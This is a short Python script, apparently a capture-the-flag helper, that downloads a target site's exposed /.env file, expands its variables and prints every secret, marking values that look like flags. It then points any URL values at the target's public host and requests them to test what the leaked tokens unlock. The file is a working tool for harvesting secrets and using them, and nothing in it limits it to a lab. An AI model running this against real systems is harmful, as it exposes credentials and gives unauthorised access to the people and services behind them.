"""Turn a leaked .env into requests: find secrets and fill URL templates.

Leaked env files often contain a token AND a URL template that uses it
(INBOX_URL=http://localhost/inbox?token=${TOKEN}). This expands ${VAR}
references, swaps internal hosts for the public base URL, and fetches each
resulting URL so you can see what the token unlocks.
"""
import re
import sys
from urllib.parse import urlsplit, urlunsplit

import requests


def parse_env(text):
    env = {}
    for line in text.splitlines():
        m = re.match(r"\s*(?:export\s+)?([A-Za-z_]\w*)\s*=\s*(.*)", line)
        if m:
            env[m.group(1)] = m.group(2).strip().strip("'\"")
    for _ in range(5):        # expand ${VAR} and $VAR
        for k, v in env.items():
            env[k] = re.sub(r"\$\{?(\w+)\}?", lambda m: env.get(m.group(1), m.group(0)), v)
    return env


def rebase(url, base):
    u, b = urlsplit(url), urlsplit(base)
    return urlunsplit((b.scheme, b.netloc, u.path, u.query, u.fragment))


if __name__ == "__main__":
    base = sys.argv[1].rstrip("/")
    env = parse_env(requests.get(f"{base}/.env", timeout=10).text)
    for k, v in env.items():
        flagish = " <-- flag?" if re.search(r"\w+\{.+\}", v) else ""
        print(f"{k} = {v}{flagish}")
        if v.startswith("http"):
            r = requests.get(rebase(v, base), timeout=10)
            print(f"   GET {rebase(v, base)} -> {r.status_code}\n   {r.text[:300]}")
